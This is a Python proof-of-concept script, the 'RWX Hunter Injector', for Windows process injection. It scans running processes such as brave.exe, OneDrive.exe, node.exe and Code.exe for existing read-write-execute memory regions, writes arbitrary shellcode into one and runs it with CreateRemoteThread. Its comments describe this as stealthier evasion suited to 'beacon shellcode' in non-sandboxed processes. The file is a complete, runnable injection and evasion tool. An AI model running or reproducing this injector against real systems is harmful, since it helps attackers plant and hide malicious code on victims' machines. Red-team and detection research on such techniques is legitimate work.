#!/usr/bin/env python3
"""
RWX Hunter Injector - PoC

Finds existing RWX memory regions in target processes and injects
shellcode without creating new RWX pages (stealthier evasion).

Usage: python rwx_injector.py <shellcode.bin>
"""

import ctypes
from ctypes import wintypes
import sys
import os

# Windows constants
PROCESS_ALL_ACCESS = 0x1F0FFF
PROCESS_QUERY_INFORMATION = 0x0400
PROCESS_VM_READ = 0x0010
PROCESS_VM_WRITE = 0x0020
PROCESS_VM_OPERATION = 0x0008
MEM_COMMIT = 0x1000
PAGE_EXECUTE_READWRITE = 0x40
TH32CS_SNAPPROCESS = 0x00000002

# Windows structures
class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize", wintypes.DWORD),
        ("cntUsage", wintypes.DWORD),
        ("th32ProcessID", wintypes.DWORD),
        ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID", wintypes.DWORD),
        ("cntThreads", wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase", wintypes.LONG),
        ("dwFlags", wintypes.DWORD),
        ("szExeFile", ctypes.c_char * 260)
    ]

class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("BaseAddress", ctypes.c_void_p),
        ("AllocationBase", ctypes.c_void_p),
        ("AllocationProtect", wintypes.DWORD),
        ("RegionSize", ctypes.c_size_t),
        ("State", wintypes.DWORD),
        ("Protect", wintypes.DWORD),
        ("Type", wintypes.DWORD)
    ]

# Load Windows APIs
kernel32 = ctypes.windll.kernel32

def find_target_process(target_names):
    """Find first target process"""
    h_snapshot = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if h_snapshot == -1:
        return None, None, None

    pe32 = PROCESSENTRY32()
    pe32.dwSize = ctypes.sizeof(PROCESSENTRY32)

    if not kernel32.Process32First(h_snapshot, ctypes.byref(pe32)):
        kernel32.CloseHandle(h_snapshot)
        return None, None, None

    while True:
        pid = pe32.th32ProcessID
        process_name = pe32.szExeFile.decode('utf-8', errors='ignore')

        # Check if process matches target names
        if any(target.lower() in process_name.lower() for target in target_names):
            # Try to open with full access
            h_process = kernel32.OpenProcess(
                PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                False,
                pid
            )
            if h_process:
                kernel32.CloseHandle(h_snapshot)
                return pid, process_name, h_process

        if not kernel32.Process32Next(h_snapshot, ctypes.byref(pe32)):
            break

    kernel32.CloseHandle(h_snapshot)
    return None, None, None

def find_injectable_rwx(h_process, min_size=4096):
    """Find injectable RWX memory region"""
    address = 0
    max_address = 0x7FFFFFFFFFFF

    while address < max_address:
        mbi = MEMORY_BASIC_INFORMATION()
        size = kernel32.VirtualQueryEx(h_process, ctypes.c_void_p(address),
                                       ctypes.byref(mbi), ctypes.sizeof(mbi))

        if size == 0 or mbi.RegionSize == 0:
            break

        # Check for RWX regions
        if (mbi.State == MEM_COMMIT and
            mbi.Protect == PAGE_EXECUTE_READWRITE and
            mbi.BaseAddress and
            mbi.RegionSize >= min_size):

            # Read a sample to check if injectable
            sample_size = min(256, mbi.RegionSize)
            buffer = ctypes.create_string_buffer(sample_size)
            bytes_read = ctypes.c_size_t()

            if kernel32.ReadProcessMemory(h_process, ctypes.c_void_p(mbi.BaseAddress),
                                         buffer, sample_size, ctypes.byref(bytes_read)):
                data = bytes(buffer[:bytes_read.value])
                zero_count = data.count(0)
                zero_percent = (zero_count / len(data)) * 100

                # If mostly zeros (>80%), it's injectable
                if zero_percent > 80:
                    return mbi.BaseAddress, mbi.RegionSize, zero_percent

        # Move to next region
        if mbi.BaseAddress:
            address = mbi.BaseAddress + mbi.RegionSize
        else:
            address += mbi.RegionSize

        if address == 0:
            break

    return None, None, None

def inject_shellcode(h_process, target_address, shellcode):
    """Inject shellcode into existing RWX region"""
    bytes_written = ctypes.c_size_t()

    # Write shellcode to the RWX region
    success = kernel32.WriteProcessMemory(
        h_process,
        ctypes.c_void_p(target_address),
        shellcode,
        len(shellcode),
        ctypes.byref(bytes_written)
    )

    if not success:
        return False, f"WriteProcessMemory failed: {kernel32.GetLastError()}"

    if bytes_written.value != len(shellcode):
        return False, f"Partial write: {bytes_written.value}/{len(shellcode)} bytes"

    return True, bytes_written.value

def create_remote_thread(h_process, start_address):
    """Create remote thread at shellcode address"""
    thread_id = wintypes.DWORD()

    h_thread = kernel32.CreateRemoteThread(
        h_process,
        None,  # Default security
        0,     # Default stack size
        ctypes.c_void_p(start_address),
        None,  # No parameter
        0,     # Run immediately
        ctypes.byref(thread_id)
    )

    if not h_thread:
        return False, f"CreateRemoteThread failed: {kernel32.GetLastError()}"

    kernel32.CloseHandle(h_thread)
    return True, thread_id.value

def format_size(size):
    """Format size in human-readable form"""
    if size < 1024:
        return f"{size} bytes"
    elif size < 1024 * 1024:
        return f"{size // 1024} KB"
    else:
        return f"{size // (1024 * 1024)} MB"

def main():
    print("=" * 70)
    print("       RWX Hunter Injector - PoC")
    print("=" * 70)
    print()

    # Check arguments
    if len(sys.argv) != 2:
        print("Usage: python rwx_injector.py <shellcode.bin>")
        print()
        print("Example: python rwx_injector.py calc.bin")
        return 1

    shellcode_path = sys.argv[1]

    # Load shellcode
    if not os.path.exists(shellcode_path):
        print(f"[!] Error: Shellcode file not found: {shellcode_path}")
        return 1

    with open(shellcode_path, 'rb') as f:
        shellcode = f.read()

    if len(shellcode) == 0:
        print("[!] Error: Shellcode file is empty")
        return 1

    print(f"[+] Loaded shellcode: {len(shellcode)} bytes")
    print()

    # Target processes (prioritized by stealth and availability)
    # Small payloads (<64KB): OneDrive, Edge WebView
    # Large payloads (>64KB): node.exe, Code.exe, Windsurf, Brave
    # NOTE: Prefer non-sandboxed processes for beacon shellcode
    # Force brave for testing calc sandboxing
    if len(shellcode) < 65536:  # 64KB
        targets = ['brave.exe', 'OneDrive.exe', 'msedgewebview2.exe']
        print("[*] Small shellcode - testing brave.exe for sandboxing:")
    else:
        # Prioritize non-sandboxed processes with large RWX
        targets = ['node.exe', 'Code.exe', 'OneDrive.exe', 'Windsurf.exe', 'msedgewebview2.exe', 'brave.exe', 'chrome.exe']
        print("[*] Large shellcode - targeting non-sandboxed processes:")

    for target in targets:
        print(f"    - {target}")
    print()

    # Find ALL target processes and check which has suitable RWX
    print("[*] Scanning all target processes for suitable RWX regions...")
    print()

    best_match = None

    h_snapshot = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if h_snapshot == -1:
        print("[!] Failed to enumerate processes")
        return 1

    pe32 = PROCESSENTRY32()
    pe32.dwSize = ctypes.sizeof(PROCESSENTRY32)

    if kernel32.Process32First(h_snapshot, ctypes.byref(pe32)):
        while True:
            pid = pe32.th32ProcessID
            process_name = pe32.szExeFile.decode('utf-8', errors='ignore')

            if any(target.lower() in process_name.lower() for target in targets):
                h_process = kernel32.OpenProcess(
                    PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                    False, pid
                )

                if h_process:
                    rwx_address, rwx_size, zero_percent = find_injectable_rwx(h_process, len(shellcode))

                    if rwx_address:
                        print(f"[+] {process_name} (PID: {pid})")
                        print(f"    RWX: 0x{rwx_address:016X}, Size: {format_size(rwx_size)}, Empty: {zero_percent:.1f}%")
                        if not best_match or rwx_size > best_match[2]:
                            if best_match:
                                kernel32.CloseHandle(best_match[3])
                            best_match = (pid, process_name, rwx_size, h_process, rwx_address, zero_percent)
                    else:
                        print(f"[-] {process_name} (PID: {pid}) - No suitable RWX region")
                        kernel32.CloseHandle(h_process)

            if not kernel32.Process32Next(h_snapshot, ctypes.byref(pe32)):
                break

    kernel32.CloseHandle(h_snapshot)

    if not best_match:
        print()
        print("[!] No process with suitable RWX region found")
        print(f"[*] Shellcode size: {format_size(len(shellcode))}")
        print("[*] Need a process with RWX region >= shellcode size")
        return 1

    pid, process_name, rwx_size, h_process, rwx_address, zero_percent = best_match

    print()
    print(f"[+] Selected target: {process_name} (PID: {pid})")
    print(f"    Address: 0x{rwx_address:016X}")
    print(f"    RWX Size: {format_size(rwx_size)}")
    print(f"    Shellcode: {format_size(len(shellcode))}")
    print(f"    Empty: {zero_percent:.1f}% zeros")
    print()

    # Inject shellcode
    print("[*] Injecting shellcode into existing RWX region...")

    success, result = inject_shellcode(h_process, rwx_address, shellcode)

    if not success:
        print(f"[!] Injection failed: {result}")
        kernel32.CloseHandle(h_process)
        return 1

    print(f"[+] Wrote {result} bytes to 0x{rwx_address:016X}")
    print()

    # Create remote thread
    print("[*] Creating remote thread to execute shellcode...")

    success, thread_id = create_remote_thread(h_process, rwx_address)

    if not success:
        print(f"[!] Thread creation failed: {thread_id}")
        kernel32.CloseHandle(h_process)
        return 1

    print(f"[+] Remote thread created: TID {thread_id}")
    print()

    # Success summary
    print("=" * 70)
    print("INJECTION SUCCESSFUL")
    print("=" * 70)
    print(f"Target: {process_name} (PID: {pid})")
    print(f"RWX Region: 0x{rwx_address:016X}")
    print(f"Shellcode: {len(shellcode)} bytes")
    print(f"Thread: {thread_id}")
    print()
    print("[+] Shellcode is executing in existing RWX memory")
    print("[*] No new RWX pages created (stealthier evasion)")
    print("[*] No VirtualProtect calls needed")

    kernel32.CloseHandle(h_process)
    return 0

if __name__ == "__main__":
    sys.exit(main())
